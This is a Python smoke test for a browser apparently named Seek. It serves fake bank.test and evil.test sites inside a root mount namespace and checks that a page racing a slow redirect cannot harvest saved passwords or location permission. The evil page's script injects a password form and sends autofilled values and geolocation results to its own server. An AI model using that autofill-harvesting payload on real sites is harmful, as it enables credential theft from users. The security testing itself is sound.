#!/usr/bin/env python3
"""A page that tries to get another site's password and permission. (Linux, root)

    sudo unshare -m dbus-run-session -- xvfb-run -a python3 tools/smoke/steal.py <the seek program> [picture.png]

evil.test sends the tab on to bank.test, which takes its time to answer. Until
it does, evil's page still runs while the tab's address already is bank.test's:
in that gap it puts up a password field and asks for the location. It must get
nothing, and bank.test itself must still be filled in. Needs openssl and
python3-cryptography; the two sites and their certificate exist only inside
`unshare -m`.
"""
import glob, http.server, json, os, socketserver, ssl, subprocess, sys, tempfile, threading, time, urllib.request
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

T = tempfile.mkdtemp(prefix="seek-steal-")
sh = lambda *a: subprocess.run(a, check=True, capture_output=True)
sh("openssl", "req", "-x509", "-newkey", "rsa:2048", "-nodes", "-days", "2", "-subj", "/CN=Seek test", "-keyout", f"{T}/ca.key", "-out", f"{T}/ca.pem")
sh("openssl", "req", "-newkey", "rsa:2048", "-nodes", "-subj", "/CN=bank.test", "-keyout", f"{T}/key", "-out", f"{T}/csr")
open(f"{T}/ext", "w").write("subjectAltName=DNS:bank.test,DNS:evil.test\n")
sh("openssl", "x509", "-req", "-in", f"{T}/csr", "-CA", f"{T}/ca.pem", "-CAkey", f"{T}/ca.key", "-CAcreateserial", "-days", "2", "-extfile", f"{T}/ext", "-out", f"{T}/pem")
for real, extra in (("/etc/ssl/certs/ca-certificates.crt", open(f"{T}/ca.pem").read()), ("/etc/hosts", "127.0.0.1 bank.test evil.test\n")):
    mine = f"{T}/{os.path.basename(real)}"
    open(mine, "w").write(open(real).read() + "\n" + extra)
    sh("mount", "--bind", mine, real)

heard = []
FORM = "<input name=user autocomplete=username><input type=password name=pass>"
BANK = f"<title>bank</title><form>{FORM}</form><script>setInterval(()=>fetch('/tell?bank='+document.querySelector('[type=password]').value),500);navigator.geolocation.getCurrentPosition(()=>fetch('/tell?location=2'),(e)=>fetch('/tell?location='+e.code))</script>"
EVIL = """<title>evil</title><script>
const tell = (k, v) => fetch('/tell?' + k + '=' + encodeURIComponent(v));
setTimeout(() => { location = '/go'; }, 500);
setTimeout(() => {
  document.body.insertAdjacentHTML('beforeend', '<form>%s</form>');
  for (let i = 0; i < 8; i++) setTimeout(() => dispatchEvent(new Event('load')), i * 200);
  setInterval(() => tell('evil', document.querySelector('[type=password]').value), 300);
  navigator.geolocation.getCurrentPosition(() => tell('location', 2), (e) => tell('location', e.code));
}, 1500);
</script><body>evil""" % FORM


class Site(http.server.BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def do_GET(self):
        host, code, body = self.headers["Host"].split(":")[0], 200, b""
        if self.path.startswith("/tell?"):
            heard.append((host, self.path[6:]))
        elif self.path == "/go":
            code = 302
        elif host == "evil.test":
            body = EVIL.encode()
        elif self.path == "/slow":
            time.sleep(9)
            code = 204
        else:
            body = BANK.encode()
        self.send_response(code)
        if code == 302:
            self.send_header("Location", f"https://bank.test:{PORT}/slow")
        if code != 204:
            self.send_header("Content-Type", "text/html")
            self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)


class Server(socketserver.ThreadingMixIn, http.server.HTTPServer):
    daemon_threads = True


server = Server(("127.0.0.1", 0), Site)
PORT = server.server_port
tls = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
tls.load_cert_chain(f"{T}/pem", f"{T}/key")
server.socket = tls.wrap_socket(server.socket, server_side=True)
threading.Thread(target=server.serve_forever, daemon=True).start()

data = f"{T}/data"
os.mkdir(data)
key, nonce = os.urandom(32), os.urandom(12)
open(f"{data}/test-vault.key", "wb").write(key)
saved = json.dumps([{"host": "bank.test", "user": "me", "pass": "SECRET", "modified": 1}]).encode()
open(f"{data}/passwords.bin", "wb").write(b"SEEK1" + nonce + AESGCM(key).encrypt(nonce, saved, None))
json.dump({"onboardingDone": "99", "claudeControl": True, "askedDefault": True, "askedClaudePlugin": True, "autoUpdate": False}, open(f"{data}/settings.json", "w"))
json.dump({"version": 1, "agents": {"Claude": {"*": {"read": "allow", "act": "allow"}}}, "sites": {"": {f"https://bank.test:{PORT}": {"location": "allow"}}}}, open(f"{data}/permissions.json", "w"))
os.chmod(data, 0o755)
log = open(f"{T}/log", "w")
app = subprocess.Popen([os.path.abspath(sys.argv[1])], env=dict(os.environ, SEEK_DATA_DIR=data, NO_PROXY="*", no_proxy="*", LIBGL_ALWAYS_SOFTWARE="1"), stdout=log, stderr=log)


def visit(url):
    c = json.load(open(f"{data}/control.json"))
    q = urllib.request.Request(f"http://127.0.0.1:{c['port']}/call", json.dumps({"tool": "open_url", "args": {"url": url, "show": True}, "agent": "Claude"}).encode(), {"Authorization": "Bearer " + c["token"], "Content-Type": "application/json"})
    return urllib.request.build_opener(urllib.request.ProxyHandler({})).open(q, timeout=40).read()


for _ in range(160):
    if os.path.exists(f"{data}/control.json"):
        break
    time.sleep(0.25)
time.sleep(3)
visit(f"https://bank.test:{PORT}/")
time.sleep(5)
if len(sys.argv) > 2:
    sh("import", "-window", "root", sys.argv[2])
visit(f"https://evil.test:{PORT}/")
time.sleep(12)
app.terminate()
app.wait(10)
got = sorted(set(heard))
print(got)
bank, evil = [v for h, v in got if h == "bank.test"], [v for h, v in got if h == "evil.test"]
# 1 is "you said no"; any other answer means it was allowed (there is no GPS here).
ALLOWED = ("location=2", "location=3")
checks = {
    "bank.test gets its own password": "bank=SECRET" in bank,
    "bank.test gets its own permission": any(v in bank for v in ALLOWED),
    "evil.test ran while bank.test was loading": any(v.startswith("evil=") for v in evil),
    "evil.test gets no password": not any("SECRET" in v for v in evil),
    "evil.test gets no permission": not any(v in evil for v in ALLOWED),
    "Seek's folder is only yours": os.stat(data).st_mode & 0o77 == 0,
}
for what, ok in checks.items():
    print("ok    " if ok else "FAILED", what)
if not checks["bank.test gets its own password"]:
    print(open(f"{T}/log").read()[-1500:])
sys.exit(0 if all(checks.values()) else 1)
